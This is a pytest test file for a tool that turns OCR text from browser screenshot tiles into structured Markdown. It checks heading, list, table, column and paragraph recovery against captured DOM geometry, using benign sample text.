"""Heading recovery for plain OCR backed by captured viewport geometry."""

from __future__ import annotations

from dataclasses import replace
import hashlib
from io import BytesIO
import re
import shutil
from typing import Any

from PIL import Image, ImageDraw, ImageFont
from playwright.async_api import async_playwright
import pytest

from app.capture import (
    CaptureManifest, CaptureResult, ScrollPolicy, SweepStats, _harvest_viewport_dom_overlay,
)
from app.citations import (
    CODE_CONTINUED, _locate_span, _source_evidence, inline_markdown_links, strip_markdown_comments,
)
from app.dom_links import DomHeading, DomTextOverlay, overlays_from_dom_boxes
from app.extraction import extract_markdown, extract_source_todos
from app.jobs import _parse_markdown_sections, _stitch_capture_markdown
from app.stitch import stitch_markdown
from app.tesseract import _literal_markdown, recognize_tile, validate_layout
from app.tiler import TileSlice


def _tile(index=0, y=0, data=b""):
    return TileSlice(
        index=index,
        png_bytes=data,
        sha256=hashlib.sha256(data).hexdigest(),
        width=900,
        height=580,
        scale=1,
        source_y_offset=y,
        viewport_y_offset=y,
        overlap_px=100,
        top_overlap_sha256="same" if index else None,
        bottom_overlap_sha256="same" if not index else None,
    )


def _box(text="Second Chapter", source="h3", y=245):
    return {
        "source": source,
        "text": text,
        "css_box": {"x": 35, "y": y, "width": 450, "height": 45},
    }


def _capture(tile, boxes):
    manifest = CaptureManifest(
        url="https://example.org/article",
        cft_label="test",
        cft_version="chrome-130.0.6723.69",
        playwright_channel="chromium",
        playwright_version="test",
        browser_transport="cdp",
        screenshot_style_hash="style",
        viewport_width=tile.width,
        viewport_height=tile.height,
        device_scale_factor=1,
        long_side_px=900,
        capture_ms=10,
        tiles_total=1,
        scroll_policy=ScrollPolicy(0, 10, 100, 480),
        sweep_stats=SweepStats(1, 580, 0, 0, 0, 1.0),
        user_agent="test",
        shrink_retry_limit=2,
        blocklist_version="test",
        blocklist_hits={},
        warnings=[],
        overlap_match_ratio=1.0,
        validation_failures=[],
        profile_id=None,
        selected_ocr_policy="tesseract",
    )
    return CaptureResult(
        manifest=manifest,
        tiles=[tile],
        dom_overlay=boxes,
        dom_snapshot=b'<h1 data-mdwb-css-y="20" data-mdwb-css-h="45" '
        b'data-mdwb-css-x="35" data-mdwb-css-w="450">Snapshot only</h1>',
    )


@pytest.mark.skipif(not shutil.which("tesseract"), reason="Optional local Tesseract unavailable")
async def test_real_recognition_preserves_section_navigation_body_and_tile():
    page = Image.new("RGB", (900, 580), "white")
    draw = ImageDraw.Draw(page)
    for y, size, label in [
        (20, 48, "Invoice 7319"),
        (88, 32, "The total is 483 dollars"),
        (245, 40, "Second Chapter"),
        (305, 32, "The final destination is Paris."),
    ]:
        draw.text((35, y), label, font=ImageFont.load_default(size=size), fill="black")
    output = BytesIO()
    page.save(output, "PNG")
    tile = _tile(data=output.getvalue())
    text = await recognize_tile(
        tile.png_bytes, executable="tesseract", language="eng", timeout_seconds=10
    )
    capture = _capture(tile, [_box("Invoice 7319", "h1", 20), _box()])
    result = _stitch_capture_markdown(capture_result=capture, chunks=[text], job_id="demo")
    sections = _parse_markdown_sections(result.markdown, navigation_base="https://example.org/")
    assert [(s["heading"], s["level"], s["anchor"]) for s in sections] == [
        ("Invoice 7319", 1, "invoice-7319"),
        ("Second Chapter", 3, "second-chapter"),
    ]
    assert all(s["tile_indices"] == [0] for s in sections)
    assert "483 dollars" in sections[0]["body"] and "Paris" in sections[1]["body"]
    assert [a.reason for a in result.dom_assists] == ["heading-h1", "heading-h3"]
    _, index, digest, _ = _locate_span(result.markdown, "Second Chapter")
    assert (index, digest) == (0, tile.sha256)


@pytest.mark.parametrize(
    ("engine", "transport"),
    [("tesseract", "pdfium"), ("focr", "cdp"), ("olmocr", "cdp")],
)
def test_heading_promotion_is_specific_to_cpu_browser_captures(engine, transport):
    capture = _capture(_tile(), [_box()])
    capture.manifest.selected_ocr_policy = engine
    capture.manifest.browser_transport = transport
    result = _stitch_capture_markdown(
        capture_result=capture, chunks=["Second Chapter"], job_id="demo"
    )
    assert not _parse_markdown_sections(result.markdown)
    assert not result.dom_assists


def test_matching_uses_only_synchronized_boxes_and_preserves_escaped_text():
    title = "C++ [API](https://example.org) <!-- source: tile_9999 -->"
    escaped = _literal_markdown(title.encode())
    text = f"Snapshot only\n\n{escaped}\n\nR3venue\n\nTail"
    capture = _capture(_tile(), [_box(title), _box("Revenue", "p", 340)])
    result = _stitch_capture_markdown(capture_result=capture, chunks=[text], job_id="demo")
    assert result.markdown.endswith(text.replace(escaped, "### " + escaped))
    assert result.markdown.count("<!-- source:") == 1
    assert result.markdown.count(escaped) == 1
    assert "Revenue" not in result.markdown
    assert not inline_markdown_links(result.markdown)
    assert len(result.dom_assists) == 1
    assert result.dom_assists[0].original_text == escaped


@pytest.mark.parametrize(
    ("line", "extra"),
    [
        ("Second chapter", []),
        ("Second Chapter!", []),
        ("Second Chapter continues", []),
        ("Second Chap", []),
        ("Secon0 Chapter", []),
        ("Wrapped text\nSecond Chapter\ncontinues here", []),
        ("Second Chapter\n\nSecond Chapter", []),
        ("Second Chapter", [_box(source="p", y=400)]),
        ("Second Chapter", [_box(source="a", y=30)]),
        ("Second Chapter", [_box(source="h4", y=30)]),
        ("```\n\nSecond Chapter\n\n```", []),
    ],
)
def test_rejects_approximate_ambiguous_and_literal_lines(line, extra):
    result = stitch_markdown(
        [line],
        [_tile()],
        dom_overlays=overlays_from_dom_boxes([_box(), *extra]),
        tesseract_text=True,
    )
    assert result.markdown.endswith(line)
    assert not result.dom_assists


@pytest.mark.parametrize(
    "geometry",
    [
        {"x": 900},
        {"y": 580},
        {"y": -10},
        {"y": 551},
        {"width": 0},
        {"height": float("inf")},
        {"x": float("nan")},
        {"y": None},
        {"x": None},
        {"source": "caption"},
        {"source": "[role='heading']"},
    ],
)
def test_rejects_unobserved_or_incomplete_boxes_and_unbounded_dom_outline(geometry):
    box = replace(overlays_from_dom_boxes([_box()])[0], **geometry)
    result = stitch_markdown(
        ["Second Chapter"],
        [_tile()],
        dom_headings=[DomHeading("Second Chapter", 3, "second chapter")],
        dom_overlays=[box],
        tesseract_text=True,
    )
    assert "###" not in result.markdown and not result.dom_assists


def test_high_dpi_clipped_tiles_and_duplicates_use_their_own_physical_box():
    tiles = [
        replace(_tile(i, 580 * i), device_scale_factor=2, scale=0.5, scale_x=0.5, scale_y=0.5)
        for i in range(2)
    ]
    box = DomTextOverlay(
        "Title",
        "title",
        "h5",
        x=55,
        y=1300,
        width=550,
        height=50,
        coordinate_space="screenshot_document",
    )
    result = stitch_markdown(["Title", "Title"], tiles, dom_overlays=[box], tesseract_text=True)
    assert result.markdown.count("##### Title") == 1
    assert result.dom_assists[0].tile_index == 1
    assert _parse_markdown_sections(result.markdown)[0]["tile_indices"] == [1]


def test_exact_overlap_keeps_one_heading_and_its_first_tile():
    result = stitch_markdown(
        ["Intro\n\nSecond Chapter\nFirst line", "Second Chapter\nFirst line\nNext line"],
        [_tile(), _tile(1, 480)],
        dom_overlays=overlays_from_dom_boxes([_box(y=505)]),
        deduplicate_overlaps=True,
        tesseract_text=True,
    )
    assert result.markdown.count("Second Chapter") == 1
    assert result.markdown.count("First line") == 1
    assert result.dedup_events[0].lines_removed == 2
    assert result.dom_assists[0].tile_index == 0
    section = _parse_markdown_sections(result.markdown)[0]
    assert section["tile_indices"] == [0, 1] and "Next line" in section["body"]


def test_approximate_overlap_cannot_remove_a_distinct_witnessed_title():
    first = "Quarterly report 2025"
    second = "Quarterly report 2026"
    result = stitch_markdown(
        [first + "\nFirst line", second + "\nFirst line\nNext line"],
        [_tile(), _tile(1, 480)],
        dom_overlays=overlays_from_dom_boxes([_box(first, y=440), _box(second, y=590)]),
        deduplicate_overlaps=True,
        tesseract_text=True,
    )
    assert result.dedup_events[0].lines_removed == 0
    sections = _parse_markdown_sections(result.markdown)
    assert [s["heading"] for s in sections] == [first, second]
    assert [s["tile_indices"] for s in sections] == [[0], [1]]


def _read(*lines, height=20) -> tuple[str, dict[str, Any]]:
    """What Tesseract returns for (text, left, top) lines of 10 pixel wide letters.

    ">300" in a text continues the line at that position.
    """
    markdown, rows = [], []
    for text, left, top in lines:
        if rows and top - rows[-1]["top"] > 1.5 * height:
            markdown.append("")
        words, letters, x = [], [], left
        for word in text.split():
            if re.fullmatch(r">\d+", word):
                x = int(word[1:])
                continue
            letters.append(word)
            words.append([x, 10 * len(word)])
            x += 10 * len(word) + 10
        text = _literal_markdown(" ".join(letters).encode())
        rows.append({
            "text": text, "left": left, "top": top, "width": x - 10 - left, "height": height, "words": words,
        })
        markdown.append(text)
    layout = {"schema": "mdwb.ocr-layout.v1", "width": 900, "height": 580, "lines": rows}
    validate_layout(layout, "\n".join(markdown))
    return "\n".join(markdown), layout


def _element(source, text, x, y, width, height, **more):
    return {"source": source, "text": text, "css_box": {"x": x, "y": y, "width": width, "height": height}, **more}


def _assemble(boxes, *tiles, **options):
    """Return the Markdown without comments, for one or more tiles of (top, lines)."""
    read = [_read(*lines) for _, lines in tiles]
    result = stitch_markdown(
        [text for text, _ in read], [_tile(index, y) for index, (y, _) in enumerate(tiles)],
        dom_overlays=overlays_from_dom_boxes(boxes), ocr_layouts=[layout for _, layout in read],
        tesseract_text=True, **options,
    )
    return re.sub(r"<!--.*?-->\n*", "", result.markdown).strip(), result


def test_lists_keep_their_signs_numbers_nesting_and_wrapped_lines():
    boxes = [
        _element("li", "Renew the lease before May", 60, 100, 300, 50, marker="disc"),
        _element("li", "Ask the harbour Pier two Pier three", 60, 155, 300, 80, marker="disc"),
        _element("li", "Pier two", 100, 180, 260, 25, marker="circle"),
        _element("li", "Pier three", 100, 205, 260, 25, marker="circle"),
        _element("li", "Order paint", 60, 300, 300, 25, marker="9."),
        _element("li", "Paint the hull", 60, 325, 300, 25, marker="10."),
        _element("li", "First clause", 60, 400, 300, 25, marker="lower-alpha"),
    ]
    text, result = _assemble(boxes, (0, [
        ("To do", 30, 60),
        ("¢ Renew the lease", 40, 102), ("before May", 60, 127),
        ("e Ask the harbour", 40, 157), ("o Pier two", 80, 182), ("Pier three", 100, 207),
        # The numbers of two items came back as one unreadable word.
        ("Order paint", 60, 302), ("Paint the hull", 60, 327),
        ("a. First clause", 30, 402), ("After the list", 30, 500),
    ]))
    assert text == (
        "To do\n\n- Renew the lease\n  before May\n- Ask the harbour\n  - Pier two\n  - Pier three\n"
        "9. Order paint\n10. Paint the hull\n- a. First clause\n\nAfter the list"
    )
    assert [assist.reason for assist in result.dom_assists] == ["list"]
    # Numbers that Tesseract returned separately from their items are not repeated.
    text, _ = _assemble(boxes, (0, [("9.", 30, 302), ("SI", 30, 327), ("Order paint", 60, 303), ("Paint the hull", 60, 328)]))
    assert text == "9. Order paint\n10. Paint the hull"


@pytest.mark.parametrize("sidebar_first", [True, False])
@pytest.mark.parametrize("wrapped", [False, True])
def test_a_sidebar_does_not_interrupt_what_goes_on_in_the_next_tile(sidebar_first, wrapped):
    text = [
        _element("p", "Dogs ride free", 40, 400, 400, 25),
        _element("p", "The harbour is open until the last ferry has left the pier", 40, 500, 400, 120),
        _element("p", "Tickets are sold on board", 40, 700, 400, 25),
    ]
    if wrapped:  # Its own words surround everything, but they don't go on at the edge.
        text.insert(0, _element("block", "Welcome Dogs ride free", 20, 50, 540, 900))
    sidebar = [
        _element("block", "Prices", 600, 100, 200, 25), _element("block", "Timetable", 600, 540, 200, 25),
        _element("block", "Contact", 600, 650, 200, 25),
    ]
    boxes = sidebar + text if sidebar_first else text + sidebar
    written, _ = _assemble([{**box, "order": order} for order, box in enumerate(boxes)], (0, [
        ("Welcome", 40, 60), ("Prices", 600, 102), ("Dogs ride free", 40, 402),
        ("The harbour is open", 40, 505), ("until the last ferry", 40, 533), ("Timetable", 600, 542),
    ]), (480, [
        ("The harbour is open", 40, 25), ("until the last ferry", 40, 53), ("Timetable", 600, 62),
        ("has left the pier", 40, 85), ("Contact", 600, 172), ("Tickets are sold on board", 40, 222),
        ("Goodbye", 40, 300),
    ]), deduplicate_overlaps=True)
    assert "The harbour is open until the last ferry has left the pier" in " ".join(written.split()), written
    assert sorted(written.split()) == sorted(
        "Welcome Prices Dogs ride free The harbour is open until the last ferry Timetable has left the pier "
        "Contact Tickets are sold on board Goodbye".split()
    )


def test_signs_read_from_icons_are_left_out_but_no_text_of_the_page():
    boxes = [
        _element("h2", "Home", 60, 40, 400, 30),
        _element("icon", "Home", 30, 42, 24, 24),  # described by the word that stands beside it
        _element("p", "Fix the cache website#58241", 60, 100, 500, 25),
        _element("icon", "", 60, 100, 24, 24),
        _element("p", "Tom & Ada", 60, 160, 300, 25),
        _element("icon", "", 100, 160, 14, 24),  # lies behind the text
        _element("icon", "Rated A", 60, 200, 24, 24),
        _element("icon", "", 60, 260, 60, 24),
        _element("pre", "go build", 60, 320, 500, 25),
        _element("icon", "", 530, 320, 24, 24),
        _element("icon", "", 60, 400, 24, 24),
    ]
    text, _ = _assemble(boxes, (0, [
        ("@ Home", 35, 45), ("& Fix the cache website#58241", 65, 102), ("Tom & Ada", 60, 162),
        ("A", 65, 202), ("logo stays", 65, 262), ("go build >535 0", 60, 322), ("fe", 62, 402), ("Last line", 60, 500),
    ]))
    assert text == (
        "## Home\n\nFix the cache website#58241\n\nTom & Ada\n\nA\n\nlogo stays\n\n```\ngo build\n```\n\nLast line"
    )


@pytest.mark.parametrize(("shown", "marker"), [
    ("Prices", "none"), ("Prices", None), ("Entirely different words here", "disc"),
])
def test_menus_cards_and_unrelated_text_do_not_become_lists(shown, marker):
    boxes = [
        _element("li", "Products", 60, 100, 90, 25, marker="none"),
        _element("li", shown, 160, 100, 90, 25, marker=marker),
    ]
    text, result = _assemble(boxes, (0, [("Products Prices", 60, 102), ("- not a list", 60, 300)]))
    assert text == "Products Prices\n\n\\- not a list"
    assert not result.dom_assists


def _table(*rows, top=100, head=True, x=(50, 250, 500), step=60):
    cells = [
        _element("th" if head and not r else "td", text, x[c], top + r * step, x[c + 1] - x[c], step, cell=[r, c, 1, 1])
        for r, row in enumerate(rows) for c, text in enumerate(row)
    ]
    whole = " ".join(text for row in rows for text in row)
    return [_element("table", whole, x[0], top, x[-1] - x[0], step * len(rows)), *cells]


def test_words_read_across_columns_go_into_their_cells():
    boxes = _table(("Ticket", "Price"), ("Day ticket for adults", "13.00 dollars on board"), ("Dog | cat", ""))
    text, result = _assemble(boxes, (0, [
        ("Prices", 50, 40), ("Ticket >260 Price >600 Menu", 60, 120),
        # A line between two cells was read as a sign of its own.
        ("Day ticket >242 | >260 13.OO dollars", 60, 165), ("for adults >260 on board", 60, 190),
        ("Dog | cat", 60, 240), ("After", 50, 400),
    ]))
    assert text == (
        "Prices\n\n| Ticket | Price |\n| --- | --- |\n| Day ticket for adults | 13.OO dollars on board |\n"
        "| Dog \\| cat |  |\n\nMenu\n\nAfter"
    )
    assert [assist.reason for assist in result.dom_assists] == ["table"]


def test_plain_tables_need_regular_rows_and_layout_tables_stay_text():
    lines = (0, [("%d >260 day of month", 60, 120), ("%m >260 month", 60, 180)])
    regular = _table(("%d", "day of month"), ("%m", "month"), head=False)
    assert _assemble(regular, lines)[0] == "|  |  |\n| --- | --- |\n| %d | day of month |\n| %m | month |"
    wide = _table(("%d", "day of month"), ("%m", "month"), head=False)
    wide[-1]["cell"] = [1, 1, 2, 1]
    around = [_element("table", "%d day of month %m month", 0, 0, 900, 580), *regular[1:3]]
    enormous = _table(("%d", "day of month"), ("%m", "month"))
    enormous[1]["cell"] = [0, 0, 30, 5000]
    for boxes in (
        wide,  # rows of different width only arrange the page
        enormous,  # filling in the declared size would keep the worker busy
        [_element("table", "x", 0, 0, 880, 570), _element("table", "y", 40, 90, 500, 300), *regular[1:4]],
        _table(("Something", "else entirely"), ("was", "shown here")),  # the page has moved on
        around,
    ):
        text, result = _assemble(boxes, lines)
        assert "|" not in text and not any(assist.reason == "table" for assist in result.dom_assists)
        assert text.split() == "%d day of month %m month".split()


def test_a_table_cut_by_a_tile_continues_without_half_or_repeated_rows():
    names = ["zero", "one", "two", "three", "four", "five", "six", "seven", "eight", "nine"]
    boxes = _table(("Name", "Value"), *((f"Row {name}", f"value {name}") for name in names[1:]), top=110)

    def row(n, top):
        return f"Row {names[n]} >260 value {names[n]}", 60, 130 + 60 * n - top

    # The first tile ends within row seven, and the second begins within row six.
    first = [("Name >260 Value", 60, 130), *(row(n, 0) for n in range(1, 7)), ("Rovv sevcn >260 va1ue", 60, 550)]
    second = [("R0w s1x >260 value s1x", 60, 10), *(row(n, 480) for n in range(7, 10)), ("After", 50, 300)]
    text, _ = _assemble(boxes, (0, first), (480, second))
    assert text.splitlines() == [
        "| Name | Value |", "| --- | --- |", *(f"| Row {name} | value {name} |" for name in names[1:]), "", "After",
    ]
    # If the second tile's table can't be read, its text still has the row left to it.
    other = [("Quite different words >260 stand here now", 60, 130), ("and none of them >260 fits the cells", 60, 190)]
    text, _ = _assemble(boxes, (0, first), (480, [second[1], *other]))
    assert text.endswith(
        "| Row six | value six |\n\nRow seven value seven\n\n"
        "Quite different words stand here now\n\nand none of them fits the cells"
    )


def test_a_table_row_that_no_tile_shows_whole_is_put_together_from_two():
    # The second tile begins below the first line of the row, and the first tile cuts its last one.
    boxes = _table(
        ("Names", "Kind"), ("BLOB", "blob"), ("CHARACTER VARCHAR NCHAR TEXT CLOB", "text column"), ("REAL", "real"),
        top=200, step=130,
    )
    first = (0, [
        ("Names >260 Kind", 60, 220), ("BLOB >260 blob", 60, 350), ("CHARACTER", 60, 465), ("VARCHAR", 60, 490),
        ("NCHAR >260 text column", 60, 515), ("TEXT", 60, 540), ("CI_0R", 60, 560),
    ])
    row = [("VARCHAR", 60, 10), ("NCHAR >260 text column", 60, 35), ("TEXT", 60, 60), ("CLOB", 60, 83)]
    text, result = _assemble(boxes, first, (480, [*row, ("REAL >260 real", 60, 130), ("After", 50, 400)]))
    table = (
        "| Names | Kind |\n| --- | --- |\n| BLOB | blob |\n| CHARACTER VARCHAR NCHAR TEXT CLOB | text column |"
    )
    assert text == f"{table}\n| REAL | real |\n\nAfter"
    # Every word can be cited in the picture that shows it.
    assert [_locate_span(result.markdown, word)[1] for word in ("CHARACTER", "TEXT", "CLOB", "text column", "REAL")] == [
        0, 0, 1, 0, 1,
    ]
    # A third tile that still shows the end of the row leaves it out as well.
    text, _ = _assemble(
        boxes, first, (480, [*row, ("REAL >260 real", 60, 130)]), (540, [("CLOB", 60, 23), ("REAL >260 real", 60, 70)]),
    )
    assert text == f"{table}\n| REAL | real |"
    # Nothing is lost or repeated if the rest of the table can't be read.
    text, _ = _assemble(boxes, first, (480, [*row, ("Quite different >260 words here now", 60, 130)]))
    assert text == f"{table}\n\nQuite different words here now"
    # Without the text of the next tile, the first one only has half of the row.
    text, _ = _assemble(boxes, first)
    assert "|" not in text


def test_a_tall_table_cell_beside_several_rows_can_end_in_the_next_tile():
    boxes = _table(("Region", "Port"), ("Ports of the north", "Bergen"), ("", "Kiel"), ("South", "Genoa"), top=200, step=130)
    boxes[3].update(cell=[1, 0, 1, 2])
    boxes[3]["css_box"]["height"] = 260
    del boxes[5]
    boxes[5].update(cell=[2, 0, 1, 1])
    text, _ = _assemble(boxes, (0, [
        ("Region >260 Port", 60, 220), ("Ports of >260 Bergen", 60, 350), ("Kiel", 260, 520),
    ]), (480, [("Kiel", 260, 40), ("the north", 60, 85), ("South >260 Genoa", 60, 130)]))
    assert text == (
        "| Region | Port |\n| --- | --- |\n| Ports of the north | Bergen |\n|  | Kiel |\n| South | Genoa |"
    )


def test_a_table_at_the_edge_of_a_tile_is_read_where_it_is_whole():
    # The second tile begins below the frame of the table and one pixel into its first row.
    boxes = _table(("Ticket", "Price"), ("Day ticket", "13 dollars"), top=479)
    boxes[0]["css_box"].update(y=470, height=135)
    first = (0, [("Before", 60, 440), ("T1cke7 >260 Pr1cc", 60, 500), ("Dav t1ckct >260 l3 do11ars", 60, 560)])
    text, _ = _assemble(boxes, first, (480, [
        ("Ticket >260 Price", 60, 20), ("Day ticket >260 13 dollars", 60, 80), ("After", 50, 200),
    ]))
    assert text == "Before\n\n| Ticket | Price |\n| --- | --- |\n| Day ticket | 13 dollars |\n\nAfter"
    # If the second tile can't read it either, its words are still there, and only once.
    text, _ = _assemble(boxes, first, (480, [("Sold out >260 today", 60, 20), ("Come back >260 tomorrow", 60, 80)]))
    assert text.split() == "Before Sold out today Come back tomorrow".split()
    # Without a next tile this is all there is.
    text, _ = _assemble(boxes, first)
    assert text.split() == "Before T1cke7 Pr1cc Dav t1ckct l3 do11ars".split()


def test_a_table_that_cannot_be_read_stays_apart_from_the_text_around_it():
    boxes = [
        _element("p", "In 2012 a group of people wrote down the rules.", 50, 100, 800, 120, breaks=[]),
        *_table(("Extension", ".md"), ("Type", "text"), top=100, x=(500, 650, 850), head=False),
    ]
    text, _ = _assemble(boxes, (0, [
        ("In 2012 a group of >510 Fxtcnsi0n >660 rnd", 60, 120), ("people wrote down >510 Tvqe >660 tcxt", 60, 160),
        ("the rules.", 60, 190),
    ]))
    lines = [line for line in text.splitlines() if line]
    assert lines[0] == "In 2012 a group of people wrote down the rules."
    assert " ".join(lines[1:]).split() == "Fxtcnsi0n rnd Tvqe tcxt".split()


def test_columns_are_read_one_after_the_other():
    boxes = [
        _element("h3", "Two keys", 50, 100, 300, 30), _element("p", "Dangerous commands wait until a second agent signs off.", 50, 140, 300, 80),
        _element("h3", "One memory", 450, 100, 300, 30), _element("block", "Lessons from old sessions become rules.", 450, 140, 300, 80),
        _element("p", "The end", 50, 395, 700, 30),
    ]
    text, result = _assemble(boxes, (0, [
        ("Two keys >460 One memory", 60, 102), ("Dangerous commands >460 Lessons from old", 60, 142),
        ("wait until a second >460 sessions become rules.", 60, 167), ("agent signs off.", 60, 192), ("The end", 60, 400),
    ]))
    assert text == (
        "### Two keys\n\nDangerous commands\nwait until a second\nagent signs off.\n\n"
        "### One memory\n\nLessons from old\nsessions become rules.\n\nThe end"
    )
    assert [assist.reason for assist in result.dom_assists] == ["heading-h3", "heading-h3", "columns"]


def test_a_menu_read_with_the_article_beside_it_is_no_part_of_it():
    whole = "A ferry carries passengers across the water, and most of them leave every hour."
    boxes = [
        _element("li", "History", 50, 100, 100, 25, order=80), _element("li", "Routes", 50, 125, 100, 25, order=83),
        _element("p", whole, 250, 100, 500, 50, order=200, breaks=[]), _element("block", "See also", 790, 100, 100, 25, order=140),
        _element("block", "Price", 50, 200, 100, 25, order=300), _element("block", "13 dollars", 600, 200, 100, 25, order=301),
        _element("block", "[1]", 50, 300, 20, 25, order=400), _element("p", whole.replace("ferry", "boat"), 80, 300, 700, 25, order=402, breaks=[]),
        _element("li", "Imprint", 50, 400, 100, 25, order=900), _element("p", "Last edited in May", 600, 400, 200, 25, order=700),
    ]
    text, _ = _assemble(boxes, (0, [
        ("History >260 A ferry carries passengers across the water, >790 See also", 60, 102),
        ("Routes >260 and most of them leave every hour.", 60, 127), ("Price >600 13 dollars", 60, 202),
        ("[1] >80 A boat carries passengers across the water, and most of them leave every hour.", 50, 302),
        ("Imprint >600 Last edited in May", 60, 402),
    ]))
    lines = [line for line in text.splitlines() if line]
    assert lines == [
        "History", "Routes", "See also", whole, "Price 13 dollars", r"\[1\] " + whole.replace("ferry", "boat"), "Last edited in May", "Imprint",
    ]


def test_text_follows_the_page_when_tesseract_reads_a_column_last():
    boxes = [
        _element("figcaption", "A ferry in Ontario where vehicles load via the front", 450, 100, 300, 90, order=7, breaks=[]),
        _element("p", "Every boat leaves on time.", 50, 100, 300, 60, order=4, breaks=[]),
        _element("block", "Before the list Pier two After the list", 50, 200, 300, 90, order=9, breaks=[]),
        _element("block", "Pier two", 60, 230, 280, 30, order=10, breaks=[]),
        # Drawn above the others, although it comes last in the page.
        _element("p", "Notice of today", 50, 40, 300, 30, order=20),
    ]
    lines = {
        "notice": ("Notice of today", 60, 42), "one": ("Every boat", 60, 102), "two": ("leaves on time.", 60, 132),
        "a": ("A ferry in Ontario", 460, 102), "b": ("where vehicles load", 460, 132), "c": ("via the front", 460, 162),
        "before": ("Before the list", 60, 202), "pier": ("Pier two", 70, 232), "after": ("After the list", 60, 262),
    }
    expected = (
        "Notice of today\n\nEvery boat leaves on time.\n\nA ferry in Ontario where vehicles load via the front\n\n"
        "Before the list\n\nPier two\n\nAfter the list"
    )
    for order in ("notice one two before pier after a b c", "a b c notice one two before pier after", "notice one a two b c before pier after"):
        text, _ = _assemble(boxes, (0, [lines[name] for name in order.split()]))
        assert re.sub(r"\n+", "\n", text) == re.sub(r"\n+", "\n", expected), order


def test_layout_tables_and_block_links_have_a_place_in_the_page():
    essay = "The crew will hand out life jackets. Dogs stay on deck."
    boxes = [
        _element("table", f"Menu {essay}", 40, 90, 700, 400, order=1),
        _element("td", "Menu", 50, 100, 100, 300, order=3, cell=[0, 0, 1, 1], breaks=[]),
        _element("td", essay, 200, 100, 300, 160, order=4, cell=[0, 1, 1, 1], breaks=[42, 66]),
        _element("a", "All essays", 550, 100, 150, 30, order=2, href="/all"),
    ]
    text, _ = _assemble(boxes, (0, [
        ("The crew will hand", 210, 102), ("out life jackets.", 210, 132),
        # Lines this close together look like one paragraph, but the page ended two lines here.
        ("Dogs stay", 210, 180), ("on deck.", 210, 210),
        ("Menu", 60, 102), ("Pictured", 60, 130), ("All essays", 560, 102),
    ]))
    assert text.endswith("\n\nThe crew will hand out life jackets.\n\nDogs stay on deck.")
    assert text.split()[:4] == ["All", "essays", "Menu", "Pictured"]


def test_repeated_wrapped_and_annotated_titles_are_found_by_position():
    boxes = [
        *(_element("h2", "Same", 50, y, 60, 30) for y in (50, 150, 250)),
        _element("h2", "A long title that wraps", 50, 350, 200, 60),
        _element("h2", "Another title", 50, 450, 200, 30), _element("p", "Same", 50, 500, 60, 25),
    ]
    text, _ = _assemble(boxes, (0, [
        ("Same [edit]", 60, 55), ("One", 60, 105), ("Same", 60, 155), ("Two", 60, 205), ("Same", 60, 255),
        ("A 1ong title", 60, 352), ("that wraps", 60, 380), ("Something else", 60, 455), ("Same", 60, 502),
    ]))
    assert text == (
        "## Same\n\n\\[edit\\]\n\nOne\n\n## Same\n\nTwo\n\n## Same\n\n## A 1ong title that wraps\n\nSomething else\n\nSame"
    )


def test_paragraph_breaks_follow_the_page():
    boxes = [
        _element("p", "The crew will hand out life jackets there.", 50, 100, 300, 70),
        _element("p", "Dogs stay on deck.", 50, 172, 300, 25),
        _element("p", "Address line Second part", 50, 300, 300, 150),
    ]
    text, _ = _assemble(boxes, (0, [
        # Tesseract saw a gap inside the first paragraph and none after it.
        ("The crew will", 60, 102), ("hand out life jackets there.", 60, 140), ("Dogs stay on deck.", 60, 170),
        ("Address line", 60, 302), ("Second part", 60, 400),
    ]))
    assert text == (
        "The crew will\nhand out life jackets there.\n\nDogs stay on deck.\n\nAddress line\n\nSecond part"
    )


def test_a_wrapped_paragraph_is_one_line_and_forced_breaks_stay():
    lines = [("The crew will hand", 60, 102), ("out life jackets.", 60, 132), ("Ask on deck", 60, 162), ("two.", 60, 192)]
    whole = "The crew will hand out life jackets. Ask on deck two."

    def read(**more):
        return _assemble([_element("p", whole, 50, 100, 300, 120, **more)], (0, lines))[0]

    assert read(breaks=[]) == whole
    # Tesseract took a wide space for the end of the line.
    parts = [("The crew", 60, 102), ("will hand", 200, 104), ("out life jackets.", 60, 132)]
    assert _assemble([_element("p", whole, 50, 100, 300, 60, breaks=[])], (0, parts))[0] == "The crew will hand out life jackets."
    # A line read across the box and what stands beside it isn't a paragraph.
    across = [("The crew will hand >400 return 0", 60, 102), ("out life jackets.", 60, 132)]
    assert _assemble([_element("p", whole, 50, 100, 300, 60, breaks=[])], (0, across))[0] == (
        "The crew will hand return 0\nout life jackets."
    )
    assert read(breaks=[45]) == "The crew will hand out life jackets.\nAsk on deck two."
    # A block inside of the paragraph begins and ends between two lines.
    assert read(breaks=[60, 90]) == "The crew will hand out life jackets.\nAsk on deck\ntwo."
    assert read() == "\n".join(text for text, _, _ in lines)  # The page didn't tell.

    boxes = [
        _element("li", "Renew the lease before May", 60, 100, 300, 60, marker="disc", breaks=[]),
        _element("li", "1. of May: order paint", 60, 160, 300, 60, marker="disc", breaks=[]),
    ]
    text, _ = _assemble(boxes, (0, [
        ("e Renew the lease", 40, 102), ("before May", 60, 132), ("e 1. of May:", 40, 162), ("order paint", 60, 192),
    ]))
    assert text == "- Renew the lease before May\n- 1\\. of May: order paint"


@pytest.mark.parametrize(("first", "second", "more", "expected"), [
    ("a two-", "cycle engine", {}, "a two-cycle engine"),
    ("the se-", "quence ends", {"hyphenated": []}, "the sequence ends"),
    ("a two-", "cycle engine", {"hyphenated": ["two-cycle"]}, "a two-cycle engine"),
    ("pre-", "and post-war", {"text": "pre- and post-war"}, "pre- and post-war"),
    ("a pier -", "closed", {"hyphenated": []}, "a pier - closed"),
])
def test_words_divided_at_the_end_of_a_line_are_joined(first, second, more, expected):
    box = _element("p", more.pop("text", "Another part of a long text"), 50, 100, 300, 60, breaks=[], **more)
    assert _assemble([box], (0, [(first, 60, 102), (second, 60, 132)]))[0] == expected


@pytest.mark.parametrize(("shown", "read", "expected"), [
    ("You can register as a citizen, if", "Youcan register asa citizen, if", "You can register as a citizen, if"),
    ("The HTML page", "The HT >125 ML page", "The HTML page"),
    ("See fetch, headers.", "See fetch , headers.", "See fetch, headers."),
    ("The snake_case names", "The snake_casenames", r"The snake\_case names"),
    # These stand apart on the screen, although the page's text has no space there.
    ("Press CtrlK to search", "Press Ctrl K to search", "Press Ctrl K to search"),
    ("by claudeClaude today", "by claude >155 Claude today", "by claude Claude today"),
    # Other letters or another place in the text prove nothing.
    ("The total is 4.83", "The total is 48 3", "The total is 48 3"),
    ("Please log in or see the login page", "Please log in or see the login page", "Please log in or see the login page"),
    ("Take in the art", "Takein heart", "Take in heart"),
])
